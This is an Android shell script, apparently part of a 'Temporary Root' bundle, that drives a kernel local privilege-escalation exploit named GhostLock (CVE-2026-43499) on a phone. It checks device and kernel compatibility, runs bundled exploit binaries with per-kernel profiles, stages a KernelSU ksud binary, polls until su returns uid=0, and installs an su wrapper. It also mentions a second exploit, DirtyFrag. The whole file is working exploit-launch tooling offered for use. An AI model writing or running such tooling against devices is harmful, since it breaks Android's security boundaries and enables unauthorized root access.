#!/system/bin/sh
# unitool.sh - Temporary Root on the device itself, no PC and no app.
#
# Lives inside the unitool-ondevice bundle next to the binaries it drives:
#   temproot-cli  ghostlock  bootstrap  profiles/<uname -r>.glk1
#
# Run it as the shell user (adb shell from a PC, from another Android device
# over wireless debugging, or from the same device with Termux + android-tools):
#   sh unitool.sh check
#   sh unitool.sh run
#   sh unitool.sh su "id"
#   sh unitool.sh clean
#
# GhostLock (CVE-2026-43499) only: it is unprivileged and self-rooting.
# DirtyFrag needs the app's IpSecManager ESP session and cannot run from shell.

DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
TIMEOUT_POLLS=20

say()  { printf '[*] %s\n' "$1"; }
warn() { printf '[!] %s\n' "$1"; }
die()  { printf '[x] %s\n' "$1"; exit 2; }

kernel_release() { uname -r; }

prop() { getprop "$1"; }

find_ksud() {
    pkg=
    for candidate in me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra \
                     com.sukisu.kpm com.resukisu.resukisu; do
        apk=$(pm path "$candidate" 2>/dev/null | head -n 1)
        case $apk in
            package:*)
                apk=${apk#package:}
                libdir=${apk%/*}/lib/arm64
                for name in libksud.so ksud; do
                    if [ -f "$libdir/$name" ]; then
                        printf '%s\n' "$libdir/$name"
                        return 0
                    fi
                done
                ;;
        esac
    done
    # Forks that ship ksud under another package name.
    find /data/app -path '*/lib/arm64/libksud.so' 2>/dev/null | head -n 1
}

cmd_check() {
    kernel=$(kernel_release)
    abi=$(prop ro.product.cpu.abi)
    printf '* model: %s %s (Android %s)\n' "$(prop ro.product.manufacturer)" \
        "$(prop ro.product.model)" "$(prop ro.build.version.release)"
    printf '* abi: %s\n' "$abi"
    printf '* kernel: %s\n' "$kernel"
    if [ -e /dev/tr ]; then
        warn 'already hooked this boot - reboot before running'
    fi
    case $abi in
        arm64-v8a) ;;
        *) warn "arm64 required; this device reports $abi" ;;
    esac
    android=$(prop ro.build.version.release | sed 's/[^0-9].*//')
    branch=$(printf '%s' "$kernel" | sed -n 's/^\([0-9][0-9]*\.[0-9][0-9]*\)\..*/\1/p')
    printf 'DirtyFrag (CVE-2026-43284): '
    case "$android:$branch" in
        12:5.10|13:5.10|13:5.15|14:5.15|14:6.1|15:6.6|16:6.12|17:6.18)
            printf 'kernel SUPPORTED - Android %s branch %s (temproot-android%s-%s.ko)\n' \
                "$android" "$branch" "$android" "$branch"
            printf '  but the ESP session (IPsec SA) can only be opened by the app\n'
            printf '  (IpSecManager): run DirtyFrag from the Temporary Root app. This\n'
            printf '  shell flow uses GhostLock below.\n'
            ;;
        *)
            printf 'UNSUPPORTED - no module for Android %s kernel branch %s\n' \
                "${android:-?}" "${branch:-?}"
            ;;
    esac
    if [ -f "$DIR/profiles/$kernel.glk1" ]; then
        printf 'GhostLock (CVE-2026-43499): SUPPORTED - bundled profile for %s\n' "$kernel"
    else
        printf 'GhostLock (CVE-2026-43499): UNSUPPORTED - no bundled profile for %s\n' "$kernel"
        printf '  bundled kernels:\n'
        for p in "$DIR"/profiles/*.glk1; do
            printf '    %s\n' "$(basename "$p" .glk1)"
        done
    fi
    ksud=$(find_ksud)
    if [ -n "$ksud" ]; then
        printf 'Manager ksud: %s\n' "$ksud"
    else
        warn 'no KernelSU-family manager found (install one; it provides ksud)'
    fi
}

cmd_run() {
    kernel=$(kernel_release)
    case $(prop ro.product.cpu.abi) in
        arm64-v8a) ;;
        *) die "arm64-v8a required, device reports $(prop ro.product.cpu.abi)" ;;
    esac
    [ -e /dev/tr ] && die 'already hooked this boot - reboot the device and run again'
    for bin in temproot-cli ghostlock bootstrap; do
        [ -f "$DIR/$bin" ] || die "$bin missing next to unitool.sh (incomplete bundle)"
    done
    profile="$DIR/profiles/$kernel.glk1"
    [ -f "$profile" ] || die "no bundled GhostLock profile for kernel $kernel - unsupported device"

    ksud_src=$(find_ksud)
    [ -n "$ksud_src" ] || die 'no KernelSU-family manager installed; it provides ksud (root handoff)'
    cp "$ksud_src" "$DIR/ksud" && chmod 755 "$DIR/ksud" \
        || die "cannot stage ksud from $ksud_src"

    cd "$DIR" || exit 2
    say "running GhostLock (CVE-2026-43499) on $kernel"
    GHOSTLOCK_HOME="$DIR" TMPDIR="$DIR" ./temproot-cli ghostlock "profiles/$kernel.glk1"
    rc=$?
    [ $rc -eq 0 ] || { warn "GhostLock core exited with code $rc - reboot before retrying"; exit "$rc"; }

    say 'waiting for KernelSU to hand root to the shell'
    i=0
    while [ $i -lt $TIMEOUT_POLLS ]; do
        sleep 1
        if su -c id 2>/dev/null | grep -q 'uid=0'; then
            say "root verified: $(su -c id 2>/dev/null)"
            printf '#!/system/bin/sh\nexec /system/bin/su "$@"\n' > "$DIR/su"
            chmod 755 "$DIR/su"
            printf '\n=== root is live ===\n'
            printf '  su -c "<cmd>"        granted by default for adb shell (no prompt)\n'
            printf '  sh unitool.sh su id  same thing via this script\n'
            printf '  su wrapper: %s/su\n' "$DIR"
            printf '  Apps: KernelSU enforces per-app grants in the kernel; allow them\n'
            printf '        once in the manager. Rebooting clears everything.\n'
            return 0
        fi
        i=$((i + 1))
    done
    die 'exploit reported success but su did not come up; reboot and retry'
}

cmd_su() {
    [ $# -gt 0 ] || die 'usage: sh unitool.sh su "<command>"'
    su -c "$*"
}

cmd_clean() {
    rm -f "$DIR/ksud" "$DIR/ksud.sh" "$DIR/su"
    say 'staged ksud/su removed; the bundle itself is untouched'
}

case $# in
    0) set -- run ;;
esac
case $1 in
    check) shift; cmd_check "$@" ;;
    run)   shift; cmd_run "$@" ;;
    su)    shift; cmd_su "$@" ;;
    clean) shift; cmd_clean "$@" ;;
    *) printf 'usage: sh unitool.sh [check|run|su "<cmd>"|clean]\n'; exit 2 ;;
esac
